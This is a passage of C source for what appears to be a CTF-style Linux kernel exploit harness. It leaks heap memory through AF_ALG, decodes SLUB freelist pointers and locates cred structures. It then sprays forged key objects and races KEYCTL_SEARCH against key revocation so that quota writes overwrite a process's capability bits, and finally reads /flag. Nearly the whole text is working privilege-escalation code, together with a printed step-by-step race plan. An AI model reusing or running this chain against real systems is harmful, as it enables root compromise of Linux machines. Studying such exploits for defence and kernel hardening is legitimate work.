        values[i] = get_u64(page + i * H_FILE_STRIDE + H_FILE_CRED);
    for (i = 0; i < H_FILES_PER_ORDER0_SLAB; i++) {
        if (!is_slab_pointer(values[i])) continue;
        for (j = 0; j < H_FILES_PER_ORDER0_SLAB; j++)
            counts[i] += values[j] == values[i];
        if (counts[i] > max) { max = counts[i]; candidate = values[i]; }
    }
    if (max < 4) return -ENOENT;
    *best = candidate; *hits = max; return 0;
}

static void extract_freelist_words(const unsigned char page[4096],
                                   uint64_t enc[H_USER_PAYLOAD_OBJECTS_PER_SLAB])
{
    int i;
    for (i = 0; i < H_USER_PAYLOAD_OBJECTS_PER_SLAB; i++)
        enc[i] = get_u64(page + i * H_USER_PAYLOAD_BUCKET +
                         H_USER_PAYLOAD_FREEPTR);
}

static int make_trainer_page(const char *path)
{
    const uint64_t base = UINT64_C(0xffff8880e50db000);
    const uint64_t random = UINT64_C(0x6d3173f9ac842b10);
    uint64_t enc[H_USER_PAYLOAD_OBJECTS_PER_SLAB];
    unsigned char page[4096];
    int i;

    memset(page, 0xa6, sizeof(page));
    make_synthetic_freelist(base, random, enc);
    for (i = 0; i < H_USER_PAYLOAD_OBJECTS_PER_SLAB; i++)
        put_u64(page + i * H_USER_PAYLOAD_BUCKET +
                H_USER_PAYLOAD_FREEPTR, enc[i]);
    return write_exact_file(path, page, sizeof(page));
}

static int retire_and_leak_payloads(size_t count, unsigned int attempts,
                                    useconds_t delay, const char *fake_path,
                                    const char *output)
{
    unsigned char fake[H_DIRECT_FAKE_BYTES], one = 0;
    unsigned char *record = NULL, *last = NULL;
    key_serial_t *serials = NULL;
    struct gap_plan plan;
    int ring, rc;
    unsigned int a;

    if (count < H_USER_PAYLOAD_OBJECTS_PER_SLAB || !attempts)
        return -EINVAL;
    rc = read_exact_file(fake_path, fake, sizeof(fake));
    if (rc)
        return rc;
    rc = build_payload_freelist_plan(&plan);
    if (rc)
        return rc;
    ring = create_keyring("retire", KEY_SPEC_PROCESS_KEYRING);
    if (ring < 0)
        return ring;
    serials = calloc(count, sizeof(*serials));
    if (!serials)
        return -ENOMEM;
    rc = spray_carriers(ring, count, fake, serials);
    if (rc)
        goto out;
    for (size_t i = 0; i < count; i++) {
        rc = update_payload(serials[i], &one, 1);
        if (rc)
            goto out;
    }
    rc = global_rcu_gp();
    if (rc)
        goto out;
    /* synchronize_rcu is not rcu_barrier; this merely gives callbacks a turn. */
    usleep(20000);

    for (a = 0; a < attempts; a++) {
        uint64_t enc[H_USER_PAYLOAD_OBJECTS_PER_SLAB];
        struct freelist_solution sol;
        size_t length = 0;
        free(record); record = NULL;
        rc = afalg_plan_record(&plan, delay, &record, &length);
        if (rc)
            goto out;
        free(last); last = record; record = NULL;
        if (length < 4096)
            continue;
        extract_freelist_words(last, enc);
        if (solve_freelist(enc, &sol) == 0) {
            rc = write_exact_file(output, last, 4096);
            if (!rc)
                printf("ORACLE_FREELIST_HIT attempt=%u base=%#" PRIx64
                       " random=%#" PRIx64 " output=%s\n",
                       a + 1, sol.base, sol.random, output);
            goto out;
        }
    }
    rc = last ? write_exact_file(output, last, 4096) : -ENODATA;
    if (!rc) {
        fprintf(stderr,
                "ORACLE_FREELIST_MISS attempts=%u last_record=%s "
                "gate=retired_virtual_slab_capture\n", attempts, output);
        rc = -ENOENT;
    }
out:
    free(record); free(last); free(serials);
    return rc;
}

static int retire_and_leak_filps(size_t count, unsigned int attempts,
                                 useconds_t delay, const char *output)
{
    int *fds = NULL, rc = 0;
    unsigned char *record = NULL, *last = NULL;
    struct gap_plan plan;
    unsigned int a;

    if (count < H_FILES_PER_ORDER0_SLAB || !attempts)
        return -EINVAL;
    rc = build_filp_cred_plan(&plan);
    if (rc)
        return rc;
    fds = calloc(count, sizeof(*fds));
    if (!fds)
        return -ENOMEM;
    for (size_t i = 0; i < count; i++) {
        fds[i] = open("/dev/null", O_RDONLY | O_CLOEXEC);
        if (fds[i] < 0) { rc = -errno; count = i; goto close_files; }
    }
close_files:
    for (size_t i = 0; i < count; i++)
        close(fds[i]);
    free(fds); fds = NULL;
    if (rc)
        goto out;
    rc = global_rcu_gp();
    if (rc)
        goto out;
    usleep(20000);

    for (a = 0; a < attempts; a++) {
        uint64_t cred;
        unsigned int hits;
        size_t length = 0;
        free(record); record = NULL;
        rc = afalg_plan_record(&plan, delay, &record, &length);
        if (rc)
            goto out;
        free(last); last = record; record = NULL;
        if (length < 4096)
            continue;
        if (scan_filp_cred(last, &cred, &hits) == 0) {
            rc = write_exact_file(output, last, 4096);
            if (!rc)
                printf("ORACLE_FILP_HIT attempt=%u cred=%#" PRIx64
                       " hits=%u output=%s\n", a + 1, cred, hits, output);
            goto out;
        }
    }
    rc = last ? write_exact_file(output, last, 4096) : -ENODATA;
    if (!rc) {
        fprintf(stderr,
                "ORACLE_FILP_MISS attempts=%u last_record=%s "
                "gate=retired_filp_page_capture\n", attempts, output);
        rc = -ENOENT;
    }
out:
    free(record); free(last); free(fds);
    return rc;
}

struct race_ctx {
    key_serial_t source_ring;
    key_serial_t destination_ring;
    key_serial_t spray_ring;
    key_serial_t *initial_serials;
    size_t initial_count;
    key_serial_t *spray_serials;
    size_t spray_count;
    uint64_t *baseline_markers;
    const unsigned char *fake;
    const char *search_type;
    const char *search_description;
    int cpu;
    unsigned int timeout_ms;
    atomic_int search_started;
    atomic_int search_done;
    long search_result;
    int search_errno;
    int sched_rc;
    int owner_index;
    int revoke_rc;
    int update_rc;
    int gp_rc;
    int spray_rc;
};

static int pin_current_thread(int cpu)
{
    cpu_set_t set;
    if (cpu < 0)
        return 0;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set) < 0 ? -errno : 0;
}

static uint64_t monotonic_msec(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000 + (uint64_t)ts.tv_nsec / 1000000;
}

static void *search_worker(void *argp)
{
    struct race_ctx *ctx = argp;
    struct sched_param idle = {0};
    int rc;

    rc = pin_current_thread(ctx->cpu);
    if (!rc && sched_setscheduler(0, SCHED_IDLE, &idle) < 0)
        rc = -errno;
    ctx->sched_rc = rc;
    atomic_store_explicit(&ctx->search_started, 1, memory_order_release);
    errno = 0;
    ctx->search_result = keyctl_raw(KEYCTL_SEARCH,
                                    (unsigned long)ctx->source_ring,
                                    (unsigned long)ctx->search_type,
                                    (unsigned long)ctx->search_description,
                                    (unsigned long)ctx->destination_ring);
    ctx->search_errno = ctx->search_result < 0 ? errno : 0;
    atomic_store_explicit(&ctx->search_done, 1, memory_order_release);
    return NULL;
}

static void *updater_worker(void *argp)
{
    struct race_ctx *ctx = argp;
    uint64_t deadline;
    unsigned char payload[H_DIRECT_FAKE_BYTES];
    size_t i;

    ctx->owner_index = -1;
    ctx->update_rc = pin_current_thread(ctx->cpu);
    if (ctx->update_rc)
        return NULL;
    while (!atomic_load_explicit(&ctx->search_started, memory_order_acquire))
        sched_yield();
    deadline = monotonic_msec() + ctx->timeout_ms;
    while (monotonic_msec() < deadline) {
        for (i = 0; i < ctx->initial_count; i++) {
            if (read_carrier(ctx->initial_serials[i], payload) == 0 &&
                get_u64(payload + H_KEY_LAST_USED) != ctx->baseline_markers[i]) {
                ctx->owner_index = (int)i;
                goto marker;
            }
        }
        if (atomic_load_explicit(&ctx->search_done, memory_order_acquire))
            break;
        /* Sleeping is what lets the same-CPU SCHED_IDLE search make progress. */
        usleep(50);
    }
    ctx->update_rc = -ETIMEDOUT;
    return NULL;

marker:
    errno = 0;
    ctx->revoke_rc = keyctl_raw(KEYCTL_REVOKE,
                                (unsigned long)ctx->destination_ring,
                                0, 0, 0) < 0 ? -errno : 0;
    ctx->update_rc = update_carrier(ctx->initial_serials[ctx->owner_index],
                                    ctx->fake);
    if (ctx->update_rc)
        return NULL;
    ctx->gp_rc = global_rcu_gp();
    if (ctx->gp_rc)
        return NULL;
    ctx->spray_rc = spray_carriers(ctx->spray_ring, ctx->spray_count,
                                   ctx->fake, ctx->spray_serials);
    return NULL;
}

static int validate_gadget_fake(const unsigned char fake[H_DIRECT_FAKE_BYTES])
{
    uint64_t flags = get_u64(fake + H_KEY_FLAGS);
    if (get_u32(fake + H_KEY_USAGE) != 1 ||
        get_u64(fake + H_KEY_USER) + 8 < H_SLAB_DATA_BASE ||
        !(flags & (UINT64_C(1) << H_KEY_FLAG_IN_QUOTA)))
        return -EINVAL;
    if (get_u16(fake + H_KEY_QUOTALEN) != 1)
        return -EINVAL;
    return 0;
}

static int run_spray(key_serial_t ring, size_t count, const char *fake_path,
                     const char *serial_path)
{
    unsigned char fake[H_DIRECT_FAKE_BYTES];
    key_serial_t *serials;
    int rc;
    if (!count)
        return -EINVAL;
    rc = read_exact_file(fake_path, fake, sizeof(fake));
    if (rc)
        return rc;
    serials = calloc(count, sizeof(*serials));
    if (!serials)
        return -ENOMEM;
    rc = spray_carriers(ring, count, fake, serials);
    if (!rc)
        rc = write_serial_file(serial_path, serials, count);
    if (!rc)
        printf("SPRAY_READY ring=%d count=%zu serials=%s fake_offset=%u\n",
               ring, count, serial_path, H_USER_PAYLOAD_HEADER);
    free(serials);
    return rc;
}

static int run_marker_poll(const char *serial_path, unsigned int timeout_ms)
{
    key_serial_t *serials = NULL;
    size_t count = 0;
    uint64_t deadline, value = 0;
    int rc, owner;

    rc = read_serial_file(serial_path, &serials, &count);
    if (rc)
        return rc;
    deadline = monotonic_msec() + timeout_ms;
    do {
        owner = find_marker_owner(serials, count, H_FAKE_MARKER_SENTINEL,
                                  &value);
        if (owner >= 0) {
            printf("MARKER_OWNER index=%d serial=%d last_used=%#" PRIx64 "\n",
                   owner, serials[owner], value);
            free(serials);
            return 0;
        }
        usleep(50);
    } while (monotonic_msec() < deadline);
    free(serials);
    return -ETIMEDOUT;
}

static int run_race_once(key_serial_t source_ring, const char *type,
                         const char *description, int cpu,
                         unsigned int timeout_ms, const char *fake_path,
                         const char *serial_path, size_t spray_count)
{
    struct race_ctx ctx = {0};
    unsigned char fake[H_DIRECT_FAKE_BYTES], payload[H_DIRECT_FAKE_BYTES];
    pthread_t search_thread, updater_thread;
    unsigned long long before, after;
    int rc, prc;

    rc = read_exact_file(fake_path, fake, sizeof(fake));
    if (rc)
        return rc;
    rc = validate_gadget_fake(fake);
    if (rc)
        return rc;
    rc = read_serial_file(serial_path, &ctx.initial_serials,
                          &ctx.initial_count);
    if (rc)
        return rc;
    ctx.baseline_markers = calloc(ctx.initial_count,
                                  sizeof(*ctx.baseline_markers));
    ctx.spray_serials = calloc(spray_count, sizeof(*ctx.spray_serials));
    if (!ctx.baseline_markers || (spray_count && !ctx.spray_serials)) {
        rc = -ENOMEM; goto out;
    }
    for (size_t i = 0; i < ctx.initial_count; i++) {
        rc = read_carrier(ctx.initial_serials[i], payload);
        if (rc)
            goto out;
        ctx.baseline_markers[i] = get_u64(payload + H_KEY_LAST_USED);
    }
    ctx.destination_ring = create_keyring("destination",
                                          KEY_SPEC_PROCESS_KEYRING);
    ctx.spray_ring = create_keyring("reclaim", KEY_SPEC_PROCESS_KEYRING);
    if (ctx.destination_ring < 0 || ctx.spray_ring < 0) {
        rc = ctx.destination_ring < 0 ? ctx.destination_ring : ctx.spray_ring;
        goto out;
    }
    /* Reject-all is the fallback failure; updater additionally revokes it. */
    if (keyctl_raw(KEYCTL_RESTRICT_KEYRING,
                   (unsigned long)ctx.destination_ring, 0, 0, 0) < 0) {
        rc = -errno; goto out;
    }
    ctx.source_ring = source_ring;
    ctx.search_type = type;
    ctx.search_description = description;
    ctx.fake = fake;
    ctx.cpu = cpu;
    ctx.timeout_ms = timeout_ms;
    ctx.spray_count = spray_count;
    before = read_cap_eff();

    prc = pthread_create(&updater_thread, NULL, updater_worker, &ctx);
    if (prc) { rc = -prc; goto out; }
    prc = pthread_create(&search_thread, NULL, search_worker, &ctx);
    if (prc) {
        atomic_store(&ctx.search_started, 1);
        pthread_join(updater_thread, NULL);
        rc = -prc; goto out;
    }
    pthread_join(search_thread, NULL);
    pthread_join(updater_thread, NULL);
    after = read_cap_eff();
    printf("RACE_RESULT owner=%d search=%ld search_errno=%d sched_rc=%d "
           "revoke_rc=%d update_rc=%d gp_rc=%d spray_rc=%d "
           "CapEff_before=%016llx CapEff_after=%016llx\n",
           ctx.owner_index, ctx.search_result, ctx.search_errno, ctx.sched_rc,
           ctx.revoke_rc, ctx.update_rc, ctx.gp_rc, ctx.spray_rc,
           before, after);
    if ((after & UINT64_C(0xffffffff)) == UINT64_C(0xffffffff) &&
        after != before) {
        int flag_rc = try_flag();
        printf("GADGET_CAP_WRITE_OBSERVED flag_rc=%d\n", flag_rc);
        rc = flag_rc;
    } else {
        rc = ctx.owner_index < 0 ? -ETIMEDOUT : -EAGAIN;
    }
out:
    free(ctx.initial_serials);
    free(ctx.baseline_markers);
    free(ctx.spray_serials);
    return rc;
}

static unsigned long long read_cap_eff(void)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256]; unsigned long long cap = 0;
    if (!f) return 0;
    while (fgets(line, sizeof(line), f))
        if (sscanf(line, "CapEff:%llx", &cap) == 1) break;
    fclose(f); return cap;
}

static int try_flag(void)
{
    char buf[256]; int fd = open("/flag", O_RDONLY); ssize_t n;
    if (fd < 0) return -errno;
    n = read(fd, buf, sizeof(buf) - 1); close(fd);
    if (n < 0) return -errno;
    buf[n] = 0; printf("FLAG_READ %s\n", buf); return 0;
}

static int selftest(void)
{
#define SELFTEST_CHECK(condition, label) do { \
    if (!(condition)) { \
        fprintf(stderr, "SELFTEST_FAIL %s\n", label); \
        return 1; \
    } \
} while (0)
    const uint64_t base = UINT64_C(0xffff8880e50db000);
    const uint64_t random = UINT64_C(0x6d3173f9ac842b10);
    uint64_t enc[H_USER_PAYLOAD_OBJECTS_PER_SLAB];
    struct freelist_solution sol;
    struct fake_spec spec = {
        .cred = UINT64_C(0xffff8881a2345100),
        .type = H_KEY_TYPE_USER_LINK,
        .domain_tag = H_DEFAULT_DOMAIN_TAG_LINK,
        .description = UINT64_C(0xffffffff83ad8b9b),
        .hash = UINT64_C(0x1122334455667789),
        .x = UINT64_C(0x5151515151510101),
    };
    unsigned char fake[H_DIRECT_FAKE_BYTES], filp[4096] = {0};
    struct gap_plan payload_plan, filp_plan;
    uint64_t cred; unsigned int hits;

    make_synthetic_freelist(base, random, enc);
    SELFTEST_CHECK(solve_freelist(enc, &sol) == 0 && sol.base == base &&
                   sol.random == random, "freelist_solver");
    build_direct_fake(fake, &spec);
    SELFTEST_CHECK(get_u32(fake + H_KEY_USAGE) == 1 &&
        get_u64(fake + H_KEY_USER) == spec.cred - H_KEY_USER_TO_CRED_DELTA &&
        get_u64(fake + H_KEY_LAST_USED) == H_FAKE_MARKER_SENTINEL,
        "fake_usage_user_marker");
    SELFTEST_CHECK(get_u64(fake + H_KEY_USER) == spec.cred - H_KEY_USER_TO_CRED_DELTA,
                   "fake_user");
    SELFTEST_CHECK((get_u64(fake + H_KEY_FLAGS) &
                    (UINT64_C(1) << H_KEY_FLAG_IN_QUOTA)) != 0,
                   "fake_quota_flag");
    SELFTEST_CHECK(get_u64(fake + H_KEY_USER) + H_KEY_USER_LOCK ==
            spec.cred + H_CRED_SECUREBITS &&
        get_u64(fake + H_KEY_USER) + H_KEY_USER_QNKEYS ==
            spec.cred + H_CRED_CAP_PERMITTED + 4 &&
        get_u64(fake + H_KEY_USER) + H_KEY_USER_QNBYTES ==
            spec.cred + H_CRED_CAP_EFFECTIVE,
        "quota_cred_overlap");
    int payload_plan_rc = build_payload_freelist_plan(&payload_plan);
    if (payload_plan_rc || payload_plan.expected_return != 4096 ||
        payload_plan.request_len != 4352)
        fprintf(stderr, "SELFTEST_DIAG payload_plan rc=%d gaps=%zu request=%zu return=%zu\n",
                payload_plan_rc, payload_plan.count, payload_plan.request_len,
                payload_plan.expected_return);
    SELFTEST_CHECK(payload_plan_rc == 0 &&
        payload_plan.expected_return == 4096 &&
        payload_plan.request_len == 4352, "payload_gap_plan");
    for (unsigned int i = 0; i < H_USER_PAYLOAD_OBJECTS_PER_SLAB; i++)
        SELFTEST_CHECK(plan_has_gap(&payload_plan,
                       i * H_USER_PAYLOAD_BUCKET + H_USER_PAYLOAD_FREEPTR),
                       "payload_target_gap");
    SELFTEST_CHECK(build_filp_cred_plan(&filp_plan) == 0 &&
                   filp_plan.expected_return == 4096, "filp_gap_plan");
    for (unsigned int i = 0; i < H_FILES_PER_ORDER0_SLAB; i++)
        SELFTEST_CHECK(plan_has_gap(&filp_plan,
                                    i * H_FILE_STRIDE + H_FILE_CRED),
                       "filp_target_gap");
    for (unsigned int i = 0; i < H_FILES_PER_ORDER0_SLAB; i++)
        put_u64(filp + i * H_FILE_STRIDE + H_FILE_CRED, spec.cred);
    SELFTEST_CHECK(scan_filp_cred(filp, &cred, &hits) == 0 &&
                   cred == spec.cred && hits == 21, "filp_cred_scanner");
    SELFTEST_CHECK(afalg_attempt_timer_selftest() == 0,
                   "afalg_attempt_timer");
    printf("SELFTEST_PASS base=%#" PRIx64 " random=%#" PRIx64
           " fake_user=%#" PRIx64 " filp_cred=%#" PRIx64 " hits=%u "
           "payload_gaps=%zu payload_request=%zu filp_gaps=%zu "
           "afalg_timeout=PASS\n",
           sol.base, sol.random, get_u64(fake + H_KEY_USER), cred, hits,
           payload_plan.count, payload_plan.request_len, filp_plan.count);
#undef SELFTEST_CHECK
    return 0;
}

static void usage(FILE *f)
{
    fprintf(f,
        "usage:\n"
        "  k2_chain_harness --selftest\n"
        "  k2_chain_harness --trainer-page OUT.bin\n"
        "  k2_chain_harness --decode-freelist PAGE.bin\n"
        "  k2_chain_harness --scan-filp PAGE.bin\n"
        "  k2_chain_harness --afalg-window GAP EXCESS DELAY_US OUT.bin\n"
        "  k2_chain_harness --afalg-freelist DELAY_US OUT.bin\n"
        "  k2_chain_harness --afalg-filp DELAY_US OUT.bin\n"
        "  k2_chain_harness --retire-leak COUNT ATTEMPTS DELAY_US FAKE.bin OUT.bin\n"
        "  k2_chain_harness --filp-leak COUNT ATTEMPTS DELAY_US OUT.bin\n"
        "  k2_chain_harness --make-fake CRED TYPE TAG DESC HASH X OUT.bin\n"
        "  k2_chain_harness --spray-fakes RING COUNT FAKE.bin SERIALS.txt\n"
        "  k2_chain_harness --poll-marker SERIALS.txt TIMEOUT_MS\n"
        "  k2_chain_harness --race-once SOURCE TYPE DESCRIPTION CPU TIMEOUT_MS FAKE.bin SERIALS.txt SPRAY_COUNT\n"
        "  k2_chain_harness --race-plan\n"
        "  k2_chain_harness --post-check\n"
        "\nTRAINER/OFFLINE modes never need a vulnerable kernel. ORACLE modes use "
        "the public AF_ALG helper. LIVE --race-once remains HOLD; see README.md.\n");
}

static int parse_u64_arg(const char *text, uint64_t *value)
{
    char *end;
    unsigned long long v;
    errno = 0;
    v = strtoull(text, &end, 0);
    if (errno || !*text || *end)
        return -EINVAL;
    *value = (uint64_t)v;
    return 0;
}

static int parse_long_arg(const char *text, long *value)
{
    char *end;
    long v;
    errno = 0;
    v = strtol(text, &end, 0);
    if (errno || !*text || *end)
        return -EINVAL;
    *value = v;
    return 0;
}

static int report_rc(const char *stage, int rc)
{
    if (!rc)
        return 0;
    fprintf(stderr, "%s: %s (%d)\n", stage,
            rc < 0 ? strerror(-rc) : "failed", rc);
    return 1;
}

static int capture_plan_file(const char *label, const struct gap_plan *plan,
                             useconds_t delay, const char *path)
{
    unsigned char *record = NULL;
    size_t length = 0;
    int rc = afalg_plan_record(plan, delay, &record, &length);
    if (!rc)
        rc = write_exact_file(path, record, length);
    if (!rc)
        printf("ORACLE_AFALG_%s gaps=%zu request=%zu expected_return=%zu "
               "actual_return=%zu output=%s\n", label, plan->count,
               plan->request_len, plan->expected_return, length, path);
    free(record);
    return rc;
}

static void print_race_plan(void)
{
    puts("LIVE_RACE_PLAN HOLD");
    puts("1 refill recovered 256-byte virtual slab slots with identical direct fakes at data+24");
    puts("2 K2-017 search worker: same CPU, SCHED_IDLE, separate reject-all destination");
    puts("3 normal-priority poller observes last_used marker, revokes destination, updates carrier");
    puts("4 MEMBARRIER_CMD_GLOBAL forces a grace period; immediate same-size spray resets usage=1");
    puts("5 resumed search fails link and key_ref_put reaches synchronous cred quota writes");
    puts("FIRST_RUNTIME_GATE callback_and_same_slot_reclaim_before_search_cleanup_and_panic");
}

int main(int argc, char **argv)
{
    if (argc == 2 && strcmp(argv[1], "--selftest") == 0)
        return selftest();
    if (argc == 3 && strcmp(argv[1], "--trainer-page") == 0)
        return report_rc("trainer-page", make_trainer_page(argv[2]));
    if (argc == 3 && strcmp(argv[1], "--decode-freelist") == 0) {
        unsigned char page[4096]; uint64_t enc[16]; struct freelist_solution s;
        int rc = read_page_file(argv[2], page);
        if (rc) { fprintf(stderr, "read: %s\n", strerror(-rc)); return 1; }
        extract_freelist_words(page, enc);
        rc = solve_freelist(enc, &s);
        if (rc) { fprintf(stderr, "solve: %s\n", strerror(-rc)); return 1; }
        printf("FREELIST_SOLVED base=%#" PRIx64 " random=%#" PRIx64
               " terminal=%d\n", s.base, s.random, s.terminal);
        return 0;
    }
    if (argc == 3 && strcmp(argv[1], "--scan-filp") == 0) {
        unsigned char page[4096]; uint64_t cred; unsigned int hits;
        int rc = read_page_file(argv[2], page);
        if (!rc) rc = scan_filp_cred(page, &cred, &hits);
        if (rc) { fprintf(stderr, "scan: %s\n", strerror(-rc)); return 1; }
        printf("FILP_CRED candidate=%#" PRIx64 " hits=%u\n", cred, hits);
        return 0;
    }
    if (argc == 6 && strcmp(argv[1], "--afalg-window") == 0) {
        uint64_t gv, ev, dv;
        unsigned char *record = NULL; size_t len = 0; int rc;
        if (parse_u64_arg(argv[2], &gv) || parse_u64_arg(argv[3], &ev) ||
            parse_u64_arg(argv[4], &dv) || gv > SIZE_MAX || ev > SIZE_MAX ||
            dv > UINT32_MAX)
            return report_rc("afalg-window-args", -EINVAL);
        rc = afalg_gap_record((size_t)gv, (size_t)ev, (useconds_t)dv,
                              &record, &len);
        if (!rc)
            rc = write_exact_file(argv[5], record, len);
        if (rc) { free(record); return report_rc("afalg-window", rc); }
        printf("AFALG_RECORD gap=%zu excess=%zu returned=%zu output=%s\n",
               (size_t)gv, (size_t)ev, len, argv[5]);
        free(record);
        return 0;
    }
    if (argc == 4 && (strcmp(argv[1], "--afalg-freelist") == 0 ||
                      strcmp(argv[1], "--afalg-filp") == 0)) {
        uint64_t dv; struct gap_plan plan; int rc;
        if (parse_u64_arg(argv[2], &dv) || dv > UINT32_MAX)
            return report_rc("afalg-plan-args", -EINVAL);
        rc = strcmp(argv[1], "--afalg-freelist") == 0 ?
             build_payload_freelist_plan(&plan) : build_filp_cred_plan(&plan);
        if (!rc)
            rc = capture_plan_file(argv[1] + 8, &plan, (useconds_t)dv,
                                   argv[3]);
        return report_rc("afalg-plan", rc);
    }
    if (argc == 7 && strcmp(argv[1], "--retire-leak") == 0) {
        uint64_t count, attempts, delay;
        if (parse_u64_arg(argv[2], &count) ||
            parse_u64_arg(argv[3], &attempts) ||
            parse_u64_arg(argv[4], &delay) || count > SIZE_MAX ||
            attempts > UINT32_MAX || delay > UINT32_MAX)
            return report_rc("retire-leak-args", -EINVAL);
        return report_rc("retire-leak",
            retire_and_leak_payloads((size_t)count, (unsigned int)attempts,
                                     (useconds_t)delay, argv[5], argv[6]));
    }
    if (argc == 6 && strcmp(argv[1], "--filp-leak") == 0) {
        uint64_t count, attempts, delay;
        if (parse_u64_arg(argv[2], &count) ||
            parse_u64_arg(argv[3], &attempts) ||
            parse_u64_arg(argv[4], &delay) || count > SIZE_MAX ||
            attempts > UINT32_MAX || delay > UINT32_MAX)
            return report_rc("filp-leak-args", -EINVAL);
        return report_rc("filp-leak",
            retire_and_leak_filps((size_t)count, (unsigned int)attempts,
                                  (useconds_t)delay, argv[5]));
    }
    if (argc == 9 && strcmp(argv[1], "--make-fake") == 0) {
        struct fake_spec s = {0};
        unsigned char fake[H_DIRECT_FAKE_BYTES]; int rc;
        if (parse_u64_arg(argv[2], &s.cred) ||
            parse_u64_arg(argv[3], &s.type) ||
            parse_u64_arg(argv[4], &s.domain_tag) ||
            parse_u64_arg(argv[5], &s.description) ||
            parse_u64_arg(argv[6], &s.hash) ||
            parse_u64_arg(argv[7], &s.x))
            return report_rc("make-fake-args", -EINVAL);
        build_direct_fake(fake, &s);
        rc = write_exact_file(argv[8], fake, sizeof(fake));
        if (rc)
            return report_rc("make-fake", rc);
        printf("FAKE_WRITTEN %s bytes=%zu user=%#" PRIx64 " marker=%#" PRIx64 "\n",
               argv[8], sizeof(fake), get_u64(fake + H_KEY_USER),
               get_u64(fake + H_KEY_LAST_USED));
        return 0;
    }
    if (argc == 6 && strcmp(argv[1], "--spray-fakes") == 0) {
        long ring; uint64_t count;
        if (parse_long_arg(argv[2], &ring) || ring < INT32_MIN ||
            ring > INT32_MAX || parse_u64_arg(argv[3], &count) ||
            count > SIZE_MAX)
            return report_rc("spray-args", -EINVAL);
        return report_rc("spray-fakes",
                         run_spray((key_serial_t)ring, (size_t)count,
                                   argv[4], argv[5]));
    }
    if (argc == 4 && strcmp(argv[1], "--poll-marker") == 0) {
        uint64_t timeout;
        if (parse_u64_arg(argv[3], &timeout) || timeout > UINT32_MAX)
            return report_rc("poll-marker-args", -EINVAL);
        return report_rc("poll-marker",
                         run_marker_poll(argv[2], (unsigned int)timeout));
    }
    if (argc == 10 && strcmp(argv[1], "--race-once") == 0) {
        long source, cpu; uint64_t timeout, sprays;
        if (parse_long_arg(argv[2], &source) || source < INT32_MIN ||
            source > INT32_MAX || parse_long_arg(argv[5], &cpu) ||
            cpu < -1 || cpu > INT32_MAX ||
            parse_u64_arg(argv[6], &timeout) || timeout > UINT32_MAX ||
            parse_u64_arg(argv[9], &sprays) || sprays > SIZE_MAX)
            return report_rc("race-args", -EINVAL);
        return report_rc("race-once",
            run_race_once((key_serial_t)source, argv[3], argv[4], (int)cpu,
                          (unsigned int)timeout, argv[7], argv[8],
                          (size_t)sprays));
    }
    if (argc == 2 && strcmp(argv[1], "--race-plan") == 0) {
        print_race_plan();
        return 0;
    }
    if (argc == 2 && strcmp(argv[1], "--post-check") == 0) {
        unsigned long long before = read_cap_eff(); int rc = try_flag();
        printf("POST_CHECK CapEff=%016llx flag_rc=%d\n", before, rc);
        return rc ? 1 : 0;
    }
    usage(stderr);
    return 2;
}
